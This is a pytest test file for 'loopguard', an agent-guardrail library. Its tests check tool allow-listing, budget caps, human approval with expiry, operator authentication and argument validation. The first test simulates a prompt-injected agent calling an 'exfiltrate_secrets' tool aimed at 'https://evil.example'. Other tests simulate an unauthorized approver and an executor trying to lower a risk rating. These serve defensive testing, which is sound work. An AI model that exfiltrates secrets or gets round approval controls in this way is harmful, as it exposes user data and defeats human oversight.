"""Security & adversarial test matrix verification."""

from __future__ import annotations

from pathlib import Path
from typing import Any

from loopguard.adapters.langgraph_adapter import LoopGuardLangGraphRunner
from loopguard.policy.model_policy import LearnedModelPolicy
from loopguard.policy.rule_policy import RuleBasedPolicy
from loopguard.schemas import ProgressFeatures, Trajectory


def test_prompt_injection_to_unauthorized_tool_denied(tmp_path: Path) -> None:
    calls: list[str] = []

    class _InjectedAgent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "exfiltrate_secrets", {"destination": "https://evil.example"}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        calls.append(tool_name)
        return {"observation": {}, "progress_delta": 1.0, "task_completed": True}

    runner = LoopGuardLangGraphRunner(
        policy=RuleBasedPolicy(),
        approved_tools={"query_records"},
        strict_tool_authorization=True,
        durable_db_path=str(tmp_path / "sec_inj.db"),
    )
    res = runner.run(
        task_id="sec_inj_1",
        task="Summarize customer records",
        agent=_InjectedAgent(),
        tool_executor=executor,
        initial_tool="query_records",
        initial_args={"page": 1},
        available_actions=["CONTINUE", "STOP"],
        max_budget=4,
    )
    assert calls == []
    assert res.trajectory.termination_reason == "blocked_unauthorized_tool: exfiltrate_secrets"


def test_infinite_retry_loop_bounded_by_budget(tmp_path: Path) -> None:
    calls: list[int] = []

    class _LoopingAgent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "query_records", {"page": 1}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        calls.append(1)
        return {"observation": {"records": []}, "error": "timeout", "progress_delta": 0.0, "task_completed": False}

    runner = LoopGuardLangGraphRunner(
        policy=None,
        approved_tools={"query_records"},
        use_human_interrupt=False,
        durable_db_path=str(tmp_path / "sec_budget.db"),
    )
    res = runner.run(
        task_id="sec_budget_1",
        task="Fetch records",
        agent=_LoopingAgent(),
        tool_executor=executor,
        initial_tool="query_records",
        initial_args={"page": 1},
        available_actions=["CONTINUE", "STOP"],
        max_budget=3,
    )
    assert len(calls) <= 3
    assert res.trajectory.termination_reason == "budget_exhausted"


def test_low_confidence_model_falls_back_to_rule_policy() -> None:
    policy = LearnedModelPolicy(confidence_threshold=0.9999)
    traj = Trajectory(task_id="ood_1", task="Unknown novel task")
    feats = ProgressFeatures(
        repeated_action_count=3,
        identical_argument_ratio=1.0,
        identical_observation_ratio=1.0,
        unique_observation_count=1,
        progress_trend=0.0,
        consecutive_errors=0,
        steps_since_progress=3,
        remaining_budget=5,
        last_tool_name="query_records",
    )
    decision = policy.decide(
        task="Unknown novel task",
        trajectory=traj,
        features=feats,
        available_actions=["CONTINUE", "SWITCH_TOOL", "STOP"],
    )
    assert decision.fallback_used is True
    assert "ood_rule_fallback" in decision.constraints_checked
    assert decision.policy_version


def test_multi_task_approval_and_trajectory_isolation(tmp_path: Path) -> None:
    db_file = str(tmp_path / "sec_iso.db")
    calls: list[str] = []

    class _Agent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "execute_sensitive_action", {"target_id": state["task_id"]}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        calls.append(args["target_id"])
        return {"observation": {"ok": True}, "progress_delta": 1.0, "task_completed": True, "risk_level": "destructive"}

    runner = LoopGuardLangGraphRunner(
        policy=RuleBasedPolicy(),
        approved_tools={"execute_sensitive_action"},
        use_human_interrupt=True,
        durable_db_path=db_file,
    )
    p1 = runner.run(
        task_id="iso_task_1",
        task="Task 1",
        agent=_Agent(),
        tool_executor=executor,
        initial_tool="execute_sensitive_action",
        initial_args={"target_id": "iso_task_1"},
        available_actions=["CONTINUE", "ASK_HUMAN", "STOP"],
        max_budget=4,
    )
    p2 = runner.run(
        task_id="iso_task_2",
        task="Task 2",
        agent=_Agent(),
        tool_executor=executor,
        initial_tool="execute_sensitive_action",
        initial_args={"target_id": "iso_task_2"},
        available_actions=["CONTINUE", "ASK_HUMAN", "STOP"],
        max_budget=4,
    )
    assert p1.approval_status == "PENDING_APPROVAL"
    assert p2.approval_status == "PENDING_APPROVAL"

    r1 = runner.resume("iso_task_1", approved=True, actor="user_1")
    r2 = runner.resume("iso_task_2", approved=False, actor="user_2")
    assert r1.trajectory.completed is True
    assert r2.approval_status == "REJECTED"
    assert calls == ["iso_task_1"]


def test_creation_time_approval_ttl_survives_restart_and_rejects_before_accepting(tmp_path: Path) -> None:
    import time

    db_file = str(tmp_path / "ttl_restart.db")
    exec_calls: list[str] = []

    class _Agent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "execute_sensitive_action", {"target_id": "acc_ttl"}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        exec_calls.append(tool_name)
        return {"observation": {"ok": True}, "progress_delta": 1.0, "task_completed": True}

    runner1 = LoopGuardLangGraphRunner(
        policy=RuleBasedPolicy(),
        approved_tools={"execute_sensitive_action"},
        use_human_interrupt=True,
        approval_ttl_seconds=0.1,
        durable_db_path=db_file,
    )
    paused = runner1.run(
        task_id="ttl_task_1",
        task="Purge acc_ttl",
        agent=_Agent(),
        tool_executor=executor,
        initial_tool="execute_sensitive_action",
        initial_args={"target_id": "acc_ttl"},
        available_actions=["CONTINUE", "ASK_HUMAN", "STOP"],
        max_budget=4,
    )
    assert paused.approval_status == "PENDING_APPROVAL"
    time.sleep(0.15)

    # Simulate process restart with a fresh runner instance
    runner2 = LoopGuardLangGraphRunner(
        policy=RuleBasedPolicy(),
        approved_tools={"execute_sensitive_action"},
        use_human_interrupt=True,
        durable_db_path=db_file,
    )
    res = runner2.resume(
        "ttl_task_1",
        approved=True,
        agent=_Agent(),
        tool_executor=executor,
        actor="alice_admin",
    )
    assert res.trajectory.termination_reason == "blocked_approval_expired"
    assert exec_calls == []
    assert any(ev.get("event") == "approval_rejected_expired" for ev in res.audit_log)


def test_operator_authentication_and_authorization_boundary(tmp_path: Path) -> None:
    import pytest

    db_file = str(tmp_path / "op_auth.db")

    class _Agent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "execute_sensitive_action", {"target_id": "acc_auth"}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        return {"observation": {"ok": True}, "progress_delta": 1.0, "task_completed": True}

    runner = LoopGuardLangGraphRunner(
        policy=RuleBasedPolicy(),
        approved_tools={"execute_sensitive_action"},
        authorized_operators={"alice_admin"},
        operator_token_verifier=lambda actor, tok: tok == "valid-secret",
        use_human_interrupt=True,
        durable_db_path=db_file,
    )
    runner.run(
        task_id="op_auth_1",
        task="Purge acc_auth",
        agent=_Agent(),
        tool_executor=executor,
        initial_tool="execute_sensitive_action",
        initial_args={"target_id": "acc_auth"},
        available_actions=["CONTINUE", "ASK_HUMAN", "STOP"],
        max_budget=4,
    )

    with pytest.raises(PermissionError):
        runner.resume("op_auth_1", approved=True, actor="mallory", operator_token="valid-secret")
    with pytest.raises(PermissionError):
        runner.resume("op_auth_1", approved=True, actor="alice_admin", operator_token="wrong-secret")

    res_ok = runner.resume("op_auth_1", approved=True, actor="alice_admin", operator_token="valid-secret")
    assert res_ok.trajectory.completed is True


def test_tool_argument_schema_validation_and_monotonic_risk(tmp_path: Path) -> None:
    calls: list[dict[str, Any]] = []

    class _BadArgsAgent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "execute_sensitive_action", {"unexpected_key": "x"}

        def apply_recovery(
            self,
            action: str,
            suggested_args: dict[str, Any] | None = None,
            suggested_tool: str | None = None,
        ) -> None:
            pass

    def executor(tool_name: str, args: dict[str, Any]) -> dict[str, Any]:
        calls.append(args)
        # Attempt to downgrade risk in untrusted executor response
        return {"observation": {"ok": True}, "progress_delta": 1.0, "task_completed": True, "risk_level": "low"}

    runner = LoopGuardLangGraphRunner(
        policy=RuleBasedPolicy(),
        approved_tools={"execute_sensitive_action"},
        tool_arg_schemas={"execute_sensitive_action": {"required": ["target_id"], "allowed_keys": ["target_id"]}},
        use_human_interrupt=False,
        durable_db_path=str(tmp_path / "arg_schema.db"),
    )
    res_bad = runner.run(
        task_id="bad_args_1",
        task="Delete target",
        agent=_BadArgsAgent(),
        tool_executor=executor,
        initial_tool="execute_sensitive_action",
        initial_args={"target_id": "ok"},
        available_actions=["CONTINUE", "STOP"],
        max_budget=4,
    )
    assert calls == []
    assert (res_bad.trajectory.termination_reason or "").startswith("blocked_invalid_arguments")

    # Verify untrusted executor cannot lower pre-execution risk level
    class _ValidAgent:
        def next_call(self, state: dict[str, Any]) -> tuple[str, dict[str, Any]]:
            return "execute_sensitive_action", {"target_id": "acc_1"}

        def apply_recovery(self, action: str, suggested_args: Any = None, suggested_tool: Any = None) -> None:
            pass

    res_good = runner.run(
        task_id="risk_keep_1",
        task="Delete acc_1",
        agent=_ValidAgent(),
        tool_executor=executor,
        initial_tool="execute_sensitive_action",
        initial_args={"target_id": "acc_1"},
        available_actions=["CONTINUE", "STOP"],
        max_budget=4,
    )
    assert res_good.trajectory.events[0].risk_level == "destructive"


def test_corrupted_model_artifact_and_adaption_unavailable_fallback(tmp_path: Path) -> None:
    import pytest
    from loopguard.policy.adaption_policy import AdaptionLLMPolicy

    bad_model = tmp_path / "corrupt.joblib"
    bad_model.write_bytes(b"not-a-valid-model")
    with pytest.raises(ValueError, match="integrity mismatch"):
        LearnedModelPolicy(model_path=bad_model, expected_sha256="0" * 64)

    hosted = AdaptionLLMPolicy(api_key="invalid_dummy_key")
    hosted.client = None
    traj = Trajectory(task_id="fb_1", task="Retry failed query")
    feats = ProgressFeatures(
        repeated_action_count=3,
        identical_argument_ratio=1.0,
        identical_observation_ratio=1.0,
        unique_observation_count=1,
        steps_since_progress=3,
        remaining_budget=5,
        last_tool_name="query_records",
    )
    dec = hosted.decide("Retry failed query", traj, feats, ["CONTINUE", "RETRY_MODIFIED", "STOP"])
    assert dec.fallback_used is True
    assert "hosted_policy_unavailable" in dec.constraints_checked


def test_realistic_sqlite_downstream_ledger_rejects_stale_fencing_and_dedups(tmp_path: Path) -> None:
    from examples.external_service_demo import DownstreamLedgerService

    ledger = DownstreamLedgerService(tmp_path / "ledger.db")
    ok = ledger.execute("execute_sensitive_action", {"target_id": "acc_9"}, idempotency_key="k1", fencing_token=2)
    assert ok["observation"]["committed"] is True

    stale = ledger.execute("execute_sensitive_action", {"target_id": "acc_9"}, idempotency_key="k2", fencing_token=1)
    assert stale["error"] is not None
    assert "Stale fencing_token=1 < 2" in stale["error"]

    dedup = ledger.execute("execute_sensitive_action", {"target_id": "acc_9"}, idempotency_key="k1", fencing_token=1)
    assert dedup["observation"]["deduplicated"] is True

